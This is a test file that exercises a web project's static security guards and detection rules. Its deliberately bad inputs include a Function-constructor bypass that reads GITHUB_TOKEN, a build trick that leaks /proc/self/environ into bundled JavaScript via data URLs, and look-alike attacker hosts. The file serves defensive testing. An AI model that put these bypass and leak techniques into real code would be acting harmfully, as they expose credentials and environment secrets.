// Guard self-tests: every rule in tests/guards/lib.mjs must FAIL on a deliberately bad snippet and PASS on a good one.
// If a guard silently stops working, this file goes red. Synthetic snippets only.
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { rmSync, writeFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import * as G from "../guards/lib.mjs";

const count = (v: unknown[]): number => v.length;

describe("banned tokens (ruling 2a)", () => {
  it.each([
    ["process", "export const x = process.env.A;"],
    ["Netlify", "export const x = Netlify.env.get('A');"],
    ["globalThis", "export const x = (globalThis as any).crypto;"],
    ["fetch", "export const x = () => fetch('/a');"],
    ["eval", "export const x = eval('1');"],
    ["Function(", "export const x = new Function('return 1');"],
    ["require(", "const fs = require('fs'); export default fs;"],
    ["XMLHttpRequest", "export const x = new XMLHttpRequest();"],
    ["atob", "export const x = atob('YQ==');"],
    ["fromCharCode", "export const x = String.fromCharCode(65);"],
    ["import()", "export const x = () => import('./a');"],
    ["element access", "export const x = window['fetch'];"],
  ])("flags %s", (_n, src) => {
    expect(count(G.scanBannedTokens(src, "src/lib/x.ts"))).toBeGreaterThan(0);
  });
  it("ignores comments, key positions and normal code", () => {
    const ok = "// uses fetch and process in a comment\nexport const o = { fetch: 1 };\nexport const s = 'we fetch nothing';\nexport const n = Math.max(1, 2);";
    expect(G.scanBannedTokens(ok, "src/lib/x.ts")).toEqual([]);
  });
});

describe("H-2: constructor access and dangerous strings", () => {
  const bad = (src: string) => G.scanDangerousStrings(src, "src/lib/x.ts");
  it.each([
    ["Bastian's bypass", 'const F = (() => 0).constructor; F("return this.process.env.GITHUB_TOKEN")();'],
    [".constructor on a string", 'export const f = "".constructor.constructor;'],
    ['["constructor"] element access', 'export const f = (() => 0)["constructor"];'],
    ["constructor key built by concatenation", 'export const f = (() => 0)["con" + "structor"];'],
    ["constructor key in a template", "export const f = (() => 0)[`constructor`];"],
    ['string "process"', 'export const k = "process";'],
    ['string "env"', "export const k = 'env';"],
    ['string "globalThis"', 'export const k = "globalThis";'],
    ['string "constructor"', 'export const k = "constructor";'],
    ['string "Function"', 'export const k = "Function";'],
    ["template literal", "export const k = `process`;"],
    ["template literal with static span", 'export const k = `${"pro"}cess`;'],
    ["concatenation", 'export const k = "proc" + "ess";'],
    ["three-part concatenation", 'export const k = "g" + "lobal" + "This";'],
    ["word inside a code string", 'export const k = "return this.process.env.X";'],
    ["live template, banned text piece", "export const k = (x: string) => `${x}.env`;"],
  ])("flags %s", (_n, src) => {
    expect(count(bad(src))).toBeGreaterThan(0);
  });
  it("does not flag clean code, comments, longer words or types", () => {
    const ok = [
      "// process env constructor Function globalThis in a comment",
      "export const a = 'environment';",
      "export const b = 'Processing your request';",
      "export const c = 'Functional';",
      "export const d = { env: 1 };",
      "export const e = `Arrive by ${'7:02 PM'}`;",
      "export const f = 'Golden ' + 'hour';",
      "export type T = 'process' | 'env';",
      "export class C { constructor(readonly x: number) {} }",
      "export const g = (o: { env: string }) => o.env;",
    ].join("\n");
    expect(bad(ok)).toEqual([]);
  });
  it("reports a folded concatenation once", () => {
    expect(count(bad('export const k = "pro" + "cess";'))).toBe(1);
  });
});

describe("H-2: server runtime sources must be deny-listed", () => {
  const files: Record<string, string> = {
    "netlify/functions/a.mts": "import { s } from '../../src/lib/score'; import type { T } from '../../src/lib/types'; export default s;",
    "src/lib/score.ts": "import { l } from './locations'; export const s = l;",
    "src/lib/locations.ts": "export const l = 1;",
    "src/lib/types.ts": "export type T = 1;",
    "src/lib/unrelated.ts": "export const u = 1;",
  };
  const read = (p: string) => files[p] ?? null;
  it("follows value imports and ignores type-only ones", () => {
    expect(G.runtimeImportClosure(read, ["netlify/functions/a.mts"])).toEqual(["netlify/functions/a.mts", "src/lib/locations.ts", "src/lib/score.ts"]);
  });
  it("follows dynamic import() and re-exports", () => {
    const f: Record<string, string> = { "netlify/functions/b.mts": "export * from '../../src/lib/x'; export const y = () => import('../../src/lib/y');", "src/lib/x.ts": "export const x = 1;", "src/lib/y.ts": "export const y = 1;" };
    expect(G.runtimeImportClosure((p) => f[p] ?? null, ["netlify/functions/b.mts"])).toContain("src/lib/y.ts");
    expect(G.runtimeImportClosure((p) => f[p] ?? null, ["netlify/functions/b.mts"])).toContain("src/lib/x.ts");
  });
  it("loads the real policy and knows deny-listed paths from open ones", async () => {
    const { readFileSync } = await import("node:fs");
    const policy = await G.loadPathPolicy(readFileSync("netlify/functions/_lib/paths.ts", "utf8"));
    expect(policy.isDenied("netlify/functions/forecast.mts")).toBe(true);
    expect(policy.isDenied("src/pages/home.ts")).toBe(false);
    expect(Array.isArray(policy.SERVER_RUNTIME_SOURCES)).toBe(true);
  });
  it("the real tree: every server runtime source and its src/ closure is deny-listed (fails until paths.ts lists them)", async () => {
    const { existsSync, readdirSync, readFileSync } = await import("node:fs");
    const policy = await G.loadPathPolicy(readFileSync("netlify/functions/_lib/paths.ts", "utf8"));
    const rd = (p: string) => (existsSync(p) ? readFileSync(p, "utf8") : null);
    const entries = readdirSync("netlify/functions").filter((n) => n.endsWith(".mts")).map((n) => `netlify/functions/${n}`);
    const reach = G.runtimeImportClosure(rd, entries).filter((f) => f.startsWith("src/"));
    expect(policy.SERVER_RUNTIME_SOURCES.filter((f) => !policy.isDenied(f))).toEqual([]);
    expect(reach.filter((f) => !policy.isDenied(f))).toEqual([]);
  });
});

describe("browser-only exemption for booking-ref.ts (reachability from netlify/**)", () => {
  const T = "src/lib/booking-ref.ts";
  const tree = (files: Record<string, string>) => (p: string) => files[p] ?? null;
  it("finds no chain when server code never imports it", () => {
    const fs = {
      "netlify/functions/forecast.mts": "import { score } from '../../src/lib/score.ts';",
      "src/lib/score.ts": "import { x } from './locations';",
      "src/lib/locations.ts": "export const x = 1;",
      [T]: "export const y = 1;",
    };
    expect(G.importChainTo(tree(fs), ["netlify/functions/forecast.mts"], T)).toBeNull();
  });
  it("finds a direct import", () => {
    const fs = { "netlify/functions/a.mts": "import { y } from '../../src/lib/booking-ref';", [T]: "export const y = 1;" };
    expect(G.importChainTo(tree(fs), ["netlify/functions/a.mts"], T)).toEqual(["netlify/functions/a.mts", T]);
  });
  it("finds an indirect and a type-only import (the module graph, not just values)", () => {
    const fs = {
      "netlify/functions/a.mts": "import { s } from '../../src/lib/booking-schema.ts';",
      "src/lib/booking-schema.ts": "import type { R } from './booking-ref';",
      [T]: "export type R = 1;",
    };
    expect(G.importChainTo(tree(fs), ["netlify/functions/a.mts"], T)).toEqual(["netlify/functions/a.mts", "src/lib/booking-schema.ts", T]);
  });
  it("copes with import cycles", () => {
    const fs = { "netlify/a.ts": "import './b';", "netlify/b.ts": "import './a';" };
    expect(G.importChainTo(tree(fs), ["netlify/a.ts"], T)).toBeNull();
  });
});

describe("import direction", () => {
  it("separates value from type-only imports", () => {
    const src = [
      "import type { A } from '../lib/a';",
      "import { type B } from '../lib/b';",
      "import { c } from '../lib/c';",
      "import d from '../lib/d';",
      "import '../lib/e';",
      "export * from '../lib/f';",
      "export type { G } from '../lib/g';",
      "export { h } from '../lib/h';",
      "const m = () => import('../lib/i');",
    ].join("\n");
    expect(G.valueImports(src, "x.ts").map((i) => i.spec)).toEqual(["../lib/c", "../lib/d", "../lib/e", "../lib/f", "../lib/h", "../lib/i"]);
  });
});

describe("dangerous HTML", () => {
  it.each([
    "el.innerHTML = userText;",
    "el.innerHTML += `<b>${x}</b>`;",
    "el.outerHTML = a + b;",
    "el['innerHTML'] = v;",
    "el.insertAdjacentHTML('beforeend', v);",
    "document.write('x');",
  ])("flags %s", (src) => {
    expect(count(G.scanDangerousHtml(src, "src/pages/x.ts"))).toBe(1);
  });
  it("allows literals, clearing and sanitizer output", () => {
    const ok = "el.innerHTML = '';\nel.innerHTML = `<b>x</b>`;\nel.innerHTML = DOMPurify.sanitize(md);\nel.textContent = x;";
    expect(G.scanDangerousHtml(ok, "src/console/x.ts")).toEqual([]);
  });
});

describe("inline styles (CSP style-src 'self')", () => {
  it("flags style attributes, style blocks, setAttribute and cssText in TS", () => {
    expect(count(G.scanInlineStyleTs("const a = '<div style=\"color:red\">';", "x.ts"))).toBe(1);
    expect(count(G.scanInlineStyleTs("const a = '<style>a{}</style>';", "x.ts"))).toBe(1);
    expect(count(G.scanInlineStyleTs("el.setAttribute('style', 'a:b');", "x.ts"))).toBe(1);
    expect(count(G.scanInlineStyleTs("el.style.cssText = 'a:b';", "x.ts"))).toBe(1);
  });
  it("allows classes and CSSOM property writes", () => {
    expect(G.scanInlineStyleTs("el.className = 'card'; el.style.setProperty('--x', '1');", "x.ts")).toEqual([]);
  });
  it("flags HTML but not HTML comments", () => {
    expect(count(G.scanInlineStyleHtml('<div style="x:y"></div>'))).toBe(1);
    expect(count(G.scanInlineStyleHtml("<style>a{}</style>"))).toBe(1);
    expect(G.scanInlineStyleHtml('<!-- <div style="x"> --><p class="a"></p>')).toEqual([]);
  });
});

describe("status text", () => {
  it("flags Booked and Confirmed as status", () => {
    expect(count(G.scanStatusText("export const a = 'You are booked!';", "x.ts"))).toBe(1);
    expect(count(G.scanStatusText("export const a = 'Confirmed';", "x.ts"))).toBe(1);
    expect(count(G.scanStatusText("export const a = `Session ${x} confirmed`;", "x.ts"))).toBe(1);
  });
  it("allows negations, rules and the verb form", () => {
    const ok = [
      "export const a = 'Not booked until Daniella confirms.';",
      "export const b = 'Events can be booked for up to 8 hours.';",
      "export const c = 'Daniella will confirm your date by email.';",
      "// Never write 'Booked'\nexport const d = 1;",
    ].join("\n");
    expect(G.scanStatusText(ok, "x.ts")).toEqual([]);
  });
});

describe("outbound hosts", () => {
  it("restricts the Open-Meteo API, Stripe and unknown hosts", () => {
    expect(count(G.scanHostsTs("const u = 'https://api.open-meteo.com/v1';", "x.ts", "src/lib/x.ts"))).toBe(1);
    expect(G.scanHostsTs("const u = 'https://api.open-meteo.com/v1';", "x.ts", "netlify/functions/_lib/open-meteo.ts")).toEqual([]);
    expect(count(G.scanHostsTs("const u = 'https://buy.stripe.com/x';", "x.ts", "src/pages/book.ts"))).toBe(1);
    expect(G.scanHostsTs("const u = 'https://buy.stripe.com/x';", "x.ts", "src/content/payment-links.ts")).toEqual([]);
    expect(count(G.scanHostsTs("const u = 'https://evil.example.net/x';", "x.ts", "src/pages/x.ts"))).toBe(1);
    expect(count(G.scanHostsTs("const u = `https://tracker.invalid/${a}`;", "x.ts", "src/pages/x.ts"))).toBe(1);
  });
});

describe("secrets", () => {
  it("flags token shapes but not bare prefixes", () => {
    // Built by concatenation so this file itself holds no token-shaped string.
    const fakeAnthropic = "sk-ant-" + "a".repeat(30);
    const fakeGithub = "github_pat_" + "B".repeat(30);
    const fakeStripe = "sk_live_" + "c".repeat(24);
    expect(count(G.scanSecrets(`const k = "${fakeAnthropic}";`))).toBe(1);
    expect(count(G.scanSecrets(`const k = "${fakeGithub}";`))).toBe(1);
    expect(count(G.scanSecrets(`const k = "${fakeStripe}";`))).toBe(1);
    expect(G.scanSecrets("// keys start with sk-ant- or github_pat_")).toEqual([]);
  });
  it("flags VITE_ secrets and server env names in code only", () => {
    expect(count(G.scanViteSecrets("import.meta.env.VITE_API_KEY"))).toBe(1);
    expect(G.scanViteSecrets("import.meta.env.VITE_APP_TITLE")).toEqual([]);
    expect(count(G.scanServerEnvNames("const k = process.env.GITHUB_TOKEN;"))).toBe(1);
    expect(G.scanServerEnvNames("// GITHUB_TOKEN lives in Netlify env\nexport const a = 1;")).toEqual([]);
  });
});

describe("blueprints", () => {
  const html = `<!-- <form name="ghost"><input name="x"></form> -->
    <form name="booking" data-netlify="true" netlify-honeypot="bot-field" hidden>
      <input name="bot-field" /><input name="email" /><textarea name="notes"></textarea>
    </form>`;
  it("parses forms, attributes and fields and ignores comments", () => {
    const f = G.parseForms(html);
    expect(Object.keys(f)).toEqual(["booking"]);
    expect(f.booking?.fields).toEqual(["bot-field", "email", "notes"]);
    expect(f.booking?.attrs["data-netlify"]).toBe("true");
    expect(f.booking?.hidden).toBe(true);
  });
  it("diffs missing, extra, duplicate and reordered fields", () => {
    expect(G.diffFieldLists(["a", "b"], ["a", "b"], "x", "y")).toEqual([]);
    expect(count(G.diffFieldLists(["a"], ["a", "b"], "x", "y"))).toBe(1);
    expect(count(G.diffFieldLists(["a", "b", "c"], ["a", "b"], "x", "y"))).toBe(1);
    expect(count(G.diffFieldLists(["a", "a", "b"], ["a", "b"], "x", "y"))).toBe(1);
    expect(count(G.diffFieldLists(["b", "a"], ["a", "b"], "x", "y"))).toBe(1);
  });
  it("pinned lists have no duplicates and the expected sizes", () => {
    expect(new Set(G.PINNED_BOOKING_FIELDS).size).toBe(27); // D-010: 25 + reply_accept, reply_decline
    expect(new Set(G.PINNED_QUESTIONNAIRE_FIELDS).size).toBe(16);
  });
});

describe("service worker", () => {
  const good = "function routeFor(r){ const p=r.url; if (p.startsWith('/console') || p.startsWith('/api/console')) return 'bypass'; return 'x'; }";
  it("accepts the bypass inside routeFor and rejects other console references", () => {
    expect(G.scanSwSourceConsoleRefs(good)).toEqual([]);
    expect(count(G.scanSwSourceConsoleRefs(`${good}\nconst PRECACHE = ['/console'];`))).toBeGreaterThan(0);
    expect(count(G.scanSwSourceConsoleRefs("function routeFor(){ return 'bypass'; }"))).toBeGreaterThan(0);
  });
  it("checks the built file the same way", () => {
    expect(G.scanSwBuiltConsoleRefs('a.startsWith("/console");b.startsWith("/api/console")')).toEqual([]);
    expect(count(G.scanSwBuiltConsoleRefs('a.startsWith("/console");b.startsWith("/api/console");c=["/console/app.js"]'))).toBe(1);
    expect(count(G.scanSwBuiltConsoleRefs("nothing"))).toBe(1);
  });
  it("detects ES module syntax", () => {
    expect(G.hasEsmExport("var a=1;export{a};")).toBe(true);
    expect(G.hasEsmExport("export default 1")).toBe(true);
    expect(G.hasEsmExport("var exportable = 1; self.addEventListener('x', () => {});")).toBe(false);
  });
});

describe("D-010 reply CSP (R1-14)", () => {
  const replyBlock = (path: string, csp: string) => `[[headers]]\n  for = "${path}"\n  [headers.values]\n    Content-Security-Policy = "${csp}"`;
  const site = `[[headers]]\n  for = "/*"\n  [headers.values]\n    Content-Security-Policy = "default-src 'self'; script-src 'self'; style-src 'self'; connect-src 'self' https://${G.SUPABASE_HOST}; frame-ancestors 'none'"`;
  const full = (path: string) => `${replyBlock(path, G.REPLY_CSP)}\n${Object.entries(G.REPLY_HEADERS).filter(([k]) => k !== "Content-Security-Policy").map(([k, v]) => `    ${k} = "${v}"`).join("\n")}`;
  it("accepts the exact reply policy on both paths", () => {
    const toml = [site, full("/reply"), full("/reply.html")].join("\n");
    expect(G.scanCsp(toml)).toEqual([]);
    expect(G.replyCspMissing(toml)).toEqual([]);
  });
  it("rejects a loosened reply policy (connect-src or inline script)", () => {
    const loose = G.REPLY_CSP.replace("connect-src 'none'", "connect-src 'self'");
    expect(count(G.scanCsp([site, replyBlock("/reply", loose)].join("\n")))).toBeGreaterThan(0);
    const inline = G.REPLY_CSP.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'");
    expect(count(G.scanCsp([site, replyBlock("/reply.html", inline)].join("\n")))).toBeGreaterThan(0);
  });
  it("fails when a reply path has no header block in the real file", () => {
    expect(count(G.replyCspMissing([site, full("/reply")].join("\n")))).toBe(1);
  });
});

describe("CSP", () => {
  const good = `[[headers]]\n[headers.values]\nContent-Security-Policy = "default-src 'self'; script-src 'self'; style-src 'self'; connect-src 'self' https://${G.SUPABASE_HOST}; frame-ancestors 'none'"`;
  it("accepts a strict policy and rejects loosened ones", () => {
    expect(G.scanCsp(good)).toEqual([]);
    expect(count(G.scanCsp(good.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'")))).toBeGreaterThan(0);
    expect(count(G.scanCsp(good.replace("style-src 'self'", "style-src 'self' 'unsafe-inline'")))).toBeGreaterThan(0);
    expect(count(G.scanCsp(good.replace("connect-src 'self' https://" + G.SUPABASE_HOST, "connect-src *")))).toBeGreaterThan(0);
    expect(count(G.scanCsp(good.replace("frame-ancestors 'none'", "")))).toBeGreaterThan(0);
    expect(count(G.scanCsp("[build]"))).toBe(1);
  });
});

describe("literal extraction", () => {
  it("reads const arrays and object literals", () => {
    expect(G.extractConstStringArray("export const A = ['x', 'y'] as const;", "A")).toEqual(["x", "y"]);
    expect(G.extractObjectConst("export const O = Object.freeze({ a: { s: '1', n: 2 } });", "O")).toEqual({ a: { s: "1", n: 2 } });
    expect(G.extractConstStringArray("export const B = 1;", "A")).toBeNull();
  });
});

/* ------------------------------------------------------------------ */
/* Security round 2: H-3 (dist guards, confine plugin) and L-5          */
/* Synthetic values only. Token-shaped strings are built at run time so this file holds none.   */
/* ------------------------------------------------------------------ */

const FAKE_KEY = "sk-ant-" + "api03-" + "S".repeat(30);
const FAKE_PAT = "github_pat_" + "Z".repeat(30);
/** What /proc/self/environ looks like: KEY=value records separated by NUL. */
const ENVIRON = ["PATH=/usr/local/bin:/usr/bin", "HOME=/root", "NODE_VERSION=22.12.0", `ANTHROPIC_API_KEY=${FAKE_KEY}`, `GITHUB_TOKEN=${FAKE_PAT}`].join("\0") + "\0";
const b64 = (s: string) => Buffer.from(s, "latin1").toString("base64");
const entry = (path: string, text: string) => ({ path, bytes: Buffer.from(text, "latin1") });
const failing = (entries: ReturnType<typeof entry>[]) => G.distContentRules(entries).filter((r) => r.violations.length > 0).map((r) => r.id);
const CLEAN_BUILD = [
  entry("index.html", '<!doctype html><link rel="manifest" href="/manifest.webmanifest"><script type="module" src="/assets/index-abc123.js"></script>'),
  entry("sw.js", "self.addEventListener('fetch',()=>{});"),
  entry("manifest.webmanifest", '{"display":"standalone"}'),
  entry("icons/icon-192.png", "\x89PNG\r\n\x1a\n" + "\0\0\0\rIHDR"),
  entry("assets/index-abc123.js", 'const a="hello";export{a};'),
  entry("assets/index-abc123.css", "body{margin:0}"),
];

describe("H-3: dist file set", () => {
  it("accepts the expected files", () => {
    expect(G.unexpectedDistFiles(["index.html", "sw.js", "manifest.webmanifest", "icons/icon-192.png", "icons/apple-touch-icon-180.png", "assets/index-B1NHfrTd.css", "assets/main-EgNib-2E.js", "assets/logo-abc.svg", "assets/pic-abc.webp", "assets/f-abc.woff2"])).toEqual([]);
  });
  it.each([
    "assets/environ-DBMQugTU",
    "assets/environ-DBMQugTU.txt",
    "assets/index-abc.js.map",
    "assets/index-abc.json",
    "assets/nested/index-abc.js",
    "environ",
    ".env",
    "icons/.env",
    "icons/x.js",
    "robots.txt",
    "_redirects",
    "console/index.html",
    "icons/../index.js",
  ])("rejects %s", (p) => {
    expect(G.unexpectedDistFiles([p])).toEqual([p]);
  });
  it("a clean fake build passes every content rule", () => {
    expect(failing(CLEAN_BUILD)).toEqual([]);
  });
});

describe("H-3: environment-dump shapes", () => {
  it("flags /proc/self/environ layout (NUL separated)", () => {
    expect(count(G.scanEnvDump(ENVIRON))).toBeGreaterThan(0);
    expect(count(G.scanEnvDump("FOO_BAR=1\0BAZ_QUX=2\0"))).toBeGreaterThan(0);
  });
  it("flags `env` output with known names and the escaped form inside a JS string", () => {
    expect(count(G.scanEnvDump("PATH=/usr/bin\nHOME=/root\n"))).toBeGreaterThan(0);
    expect(count(G.scanEnvDump('export default "HOME=/root\\nLANG=C"'))).toBeGreaterThan(0);
    expect(count(G.scanEnvDump('export default "AB_C=1\\u0000DE_F=2"'))).toBeGreaterThan(0);
  });
  it("flags three UPPER_CASE= lines even with unknown names", () => {
    expect(count(G.scanEnvDump("ALPHA_ONE=1\nBETA_TWO=2\nGAMMA_THREE=3\n"))).toBeGreaterThan(0);
  });
  it("does not echo values (they may be secrets)", () => {
    expect(JSON.stringify(G.scanEnvDump(ENVIRON))).not.toContain(FAKE_KEY);
  });
  it("leaves normal JS, CSS and HTML alone", () => {
    const ok = 'const PATH_SEP="/";a.HOME=1;var x=y===z;if(a==="PATH"){}\n.a{--x:1}\n<a href="/?a=b&c=d">x</a>\nconst T = 1;';
    expect(G.scanEnvDump(ok)).toEqual([]);
  });
});

describe("H-3: data: URLs are decoded and scanned", () => {
  it("decodes base64 and percent-encoded payloads", () => {
    const [a] = G.extractDataUrls(`x="data:text/plain;base64,${b64("hello")}";`);
    expect(a?.text).toBe("hello");
    expect(a?.mime).toBe("text/plain");
    const [c] = G.extractDataUrls('a{background:url("data:image/svg+xml,%3Csvg%20a%3D%271%27%3E%3C%2Fsvg%3E")}');
    expect(c?.text).toBe("<svg a='1'></svg>");
    const [u] = G.extractDataUrls("a{background:url(data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)}");
    expect(u?.text).toBe("<svg></svg>");
  });
  it("Bastian's vector: ?url&inline puts the environment into the JS as a base64 data URL", () => {
    const js = `const p="data:application/octet-stream;base64,${b64(ENVIRON)}";console.log(p);`;
    const bad = failing([...CLEAN_BUILD.filter((e) => e.path !== "assets/index-abc123.js"), entry("assets/index-abc123.js", js)]);
    expect(bad).toEqual(expect.arrayContaining(["dist-secrets", "dist-env", "dist-env-dump", "dist-data-urls"]));
  });
  it("a plain-text env dump inside the JS (?raw) is caught", () => {
    const js = `export default ${JSON.stringify(ENVIRON)};`;
    expect(failing([...CLEAN_BUILD.filter((e) => e.path !== "assets/index-abc123.js"), entry("assets/index-abc123.js", js)])).toEqual(expect.arrayContaining(["dist-secrets", "dist-env-dump"]));
  });
  it("a secret hidden in a CSS data: URL (percent-encoded and base64) is caught", () => {
    const enc = `a{background:url("data:image/svg+xml,${encodeURIComponent(`<svg><!-- ${FAKE_PAT} --></svg>`)}")}`;
    const bas = `a{background:url(data:image/svg+xml;base64,${b64(`<svg><!-- ${FAKE_KEY} --></svg>`)})}`;
    for (const css of [enc, bas]) {
      expect(failing([...CLEAN_BUILD.filter((e) => e.path !== "assets/index-abc123.css"), entry("assets/index-abc123.css", css)])).toContain("dist-secrets");
    }
  });
  it("a data: URL nested inside a data: URL is decoded too", () => {
    const inner = `data:text/plain;base64,${b64(ENVIRON)}`;
    const js = `x="data:text/plain;base64,${b64(`<svg href="${inner}"/>`)}";`;
    expect(failing([entry("assets/a.js", js)])).toContain("dist-env-dump");
  });
  it("base64 with JS escapes and url-safe characters still decodes", () => {
    const raw = b64(ENVIRON);
    const js = `x="data:application/octet-stream;base64,${raw.slice(0, 40)}\\n${raw.slice(40)}";`;
    expect(failing([entry("assets/a.js", js)])).toContain("dist-env-dump");
  });
  it("flags unknown-type data URLs but not images", () => {
    expect(count(G.scanDataUrlTypes('x="data:application/octet-stream;base64,AAAA"'))).toBe(1);
    expect(count(G.scanDataUrlTypes('x="data:;base64,AAAA"'))).toBe(1);
    expect(G.scanDataUrlTypes('a{background:url("data:image/svg+xml,%3Csvg%2F%3E")} b="data:image/png;base64,AAAA"')).toEqual([]);
  });
  it("a clean inlined SVG data URL passes every rule", () => {
    const css = 'a{background:url("data:image/svg+xml,%3Csvg%20xmlns%3D%27http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%27%3E%3C%2Fsvg%3E")}';
    expect(failing([...CLEAN_BUILD.filter((e) => e.path !== "assets/index-abc123.css"), entry("assets/index-abc123.css", css)])).toEqual([]);
  });
});

describe("H-3: the regression build (what `import \"/proc/self/environ?url\"` leaves in dist/)", () => {
  it("fails on an extension-less environ-<hash> file whatever it contains", () => {
    expect(failing([...CLEAN_BUILD, entry("assets/environ-DBMQugTU", ENVIRON)])).toEqual(expect.arrayContaining(["dist-file-set", "dist-secrets", "dist-env", "dist-env-dump"]));
    expect(failing([...CLEAN_BUILD, entry("assets/environ-DBMQugTU", "nothing interesting")])).toEqual(["dist-file-set"]);
  });
  it("scans a file with an innocent extension too", () => {
    expect(failing([...CLEAN_BUILD, entry("assets/logo-abc.svg", `<svg><!-- ${FAKE_KEY} --></svg>`)])).toContain("dist-secrets");
    expect(failing([...CLEAN_BUILD, entry("assets/pic-abc.png", ENVIRON)])).toContain("dist-env-dump");
  });
});

describe("H-3: vite.config.ts must carry the confineToRepo plugin", () => {
  const plugin = `
    function confineToRepo(): Plugin {
      return {
        name: "confine-to-repo",
        enforce: "pre",
        load(id) { if (!inside(id)) this.error("refused"); return null; },
        generateBundle(_o, bundle) { for (const o of Object.values(bundle)) if (!inside(o.fileName)) this.error("refused"); },
      };
    }`;
  const good = `import { defineConfig } from "vite";${plugin}\nexport default defineConfig({ plugins: [confineToRepo()], build: {} });`;
  it("accepts the reviewed plugin, called in plugins", () => {
    expect(G.scanViteConfigConfinement(good)).toEqual([]);
    expect(G.scanViteConfigConfinement(good.replace("plugins: [confineToRepo()]", "plugins: [other(), confineToRepo()]"))).toEqual([]);
  });
  it("accepts an arrow function and a plugins constant", () => {
    const arrow = good.replace(/function confineToRepo\(\): Plugin \{/, "const confineToRepo = (): Plugin => {");
    expect(G.scanViteConfigConfinement(arrow)).toEqual([]);
    expect(G.scanViteConfigConfinement(good.replace("plugins: [confineToRepo()]", "plugins").replace("export default", "const plugins = [confineToRepo()];\nexport default"))).toEqual([]);
  });
  it.each([
    ["no plugin at all", 'import { defineConfig } from "vite";\nexport default defineConfig({ build: {} });'],
    ["defined but not in plugins", good.replace("plugins: [confineToRepo()]", "plugins: []")],
    ["only mentioned, not called", good.replace("plugins: [confineToRepo()]", "plugins: [confineToRepo]")],
    ["commented out", `${plugin}\nexport default defineConfig({ // plugins: [confineToRepo()],\n build: {} });`],
    ["a stub that checks nothing", good.replace(/this\.error\("refused"\)/g, "void 0")],
    ["no generateBundle hook", good.replace(/generateBundle\([\s\S]*?\},\n/, "")],
    ["not enforce pre", good.replace('enforce: "pre"', 'enforce: "post"')],
  ])("fails: %s", (_n, src) => {
    expect(count(G.scanViteConfigConfinement(src))).toBeGreaterThan(0);
  });
});

describe("L-5: relative imports in netlify/** name a .ts or .mts file", () => {
  const bad = (src: string) => G.scanImportExtensions(src, "netlify/functions/x.mts");
  it("accepts explicit extensions and bare package names", () => {
    const ok = [
      'import { a } from "./_lib/a.ts";',
      'import type { B } from "../../src/lib/b.ts";',
      'import c from "./c.mts";',
      'export * from "./d.ts";',
      'export type { E } from "./e.ts";',
      'import { Z } from "zod";',
      'import { getStore } from "@netlify/blobs";',
      'import fs from "node:fs";',
      'const m = () => import("./f.ts");',
      'type T = import("./g.ts").G;',
    ].join("\n");
    expect(bad(ok)).toEqual([]);
  });
  it.each([
    ["no extension", 'import { a } from "./_lib/a";'],
    ["type import without extension", 'import type { A } from "../../src/lib/score";'],
    ["re-export", 'export * from "./a";'],
    ["named re-export", 'export { x } from "../a";'],
    ["dynamic import", 'const m = () => import("./a");'],
    ["import type node", 'type T = import("./a").A;'],
    [".js extension", 'import { a } from "./a.js";'],
    [".tsx extension", 'import { a } from "./a.tsx";'],
    ["directory import", 'import { a } from "./lib/";'],
    ["bare .ts", 'import { a } from "./.ts";'],
    ["non-literal dynamic import", "const m = (n: string) => import(`./${n}.ts`);"],
  ])("flags %s", (_n, src) => {
    expect(count(bad(src))).toBe(1);
  });
  it("ignores comments and strings that look like imports", () => {
    expect(bad('// import { a } from "./a";\nconst s = \'import x from "./b"\';')).toEqual([]);
  });
});

/* ------------------------------------------------------------------ */
/* Phase 1 client accounts (D-009 A2). Every value below is synthetic. */
/* ------------------------------------------------------------------ */

const HOST = G.SUPABASE_HOST;
const CONFIG = "src/content/supabase-config.ts";
// Built at run time so this file holds no key-shaped literal.
const fakeSecretKey = "sb_secret_" + "x".repeat(24);
const fakePublishable = "sb_publishable_" + "EXAMPLE";
const b64url = (o: unknown) => Buffer.from(JSON.stringify(o)).toString("base64url");
const fakeJwt = (payload: Record<string, unknown>) => `${b64url({ alg: "HS256", typ: "JWT" })}.${b64url(payload)}.${"s".repeat(16)}`;

describe("Supabase host (restricted)", () => {
  it("is registered with exactly two owners", () => {
    expect(G.RESTRICTED_HOSTS[HOST]).toEqual([CONFIG, "netlify.toml"]);
  });
  it("passes in the two owner files", () => {
    expect(G.scanSupabaseHost(`export const URL = "https://${HOST}";`, CONFIG)).toEqual([]);
    expect(G.scanSupabaseHost(`connect-src 'self' https://${HOST};`, "netlify.toml")).toEqual([]);
  });
  it("fails in any other file, with or without a scheme", () => {
    expect(count(G.scanSupabaseHost(`const u = "https://${HOST}/auth/v1";`, "src/api.ts"))).toBe(1);
    expect(count(G.scanSupabaseHost(`const h = "${HOST}";`, "src/auth/client.ts"))).toBe(1);
    expect(count(G.scanHostsTs(`const u = "https://${HOST}";`, "x.ts", "src/pages/book.ts"))).toBe(1);
    expect(G.scanHostsTs(`const u = "https://${HOST}";`, "x.ts", CONFIG)).toEqual([]);
  });
  it("fails on look-alike hosts, even in an owner file", () => {
    const lookalikes = [
      `${HOST}.evil.example`, `evil-${HOST}`, `${HOST.replace("supabase.co", "supabase.com")}`, "other-project.supabase.co",
      "xyzcompany.supabase.co", `${HOST.split(".")[0]}.supabase.co.attacker.invalid`, "KZLSRVOOFSFGESFWFBKY.SUPABASE.CO.evil.example", "supabase.co",
    ];
    for (const h of lookalikes) {
      expect(count(G.scanSupabaseHost(`const u = "https://${h}";`, CONFIG)), h).toBeGreaterThan(0);
      expect(count(G.scanHostsTs(`const u = "https://${h}";`, "x.ts", CONFIG)), h).toBeGreaterThan(0);
    }
  });
  it("does not flag the package name or unrelated hosts", () => {
    expect(G.scanSupabaseHost(`import { createClient } from "@supabase/supabase-js";`, "src/auth/client.ts")).toEqual([]);
    expect(G.scanSupabaseHost('const u = "https://api.open-meteo.com";', "src/api.ts")).toEqual([]);
  });
});

describe("Supabase publishable key (source)", () => {
  it("is allowed only in supabase-config.ts", () => {
    expect(G.scanPublishableKey(`export const KEY = "${fakePublishable}";`, CONFIG)).toEqual([]);
    expect(count(G.scanPublishableKey(`const k = "${fakePublishable}";`, "src/auth/client.ts"))).toBe(1);
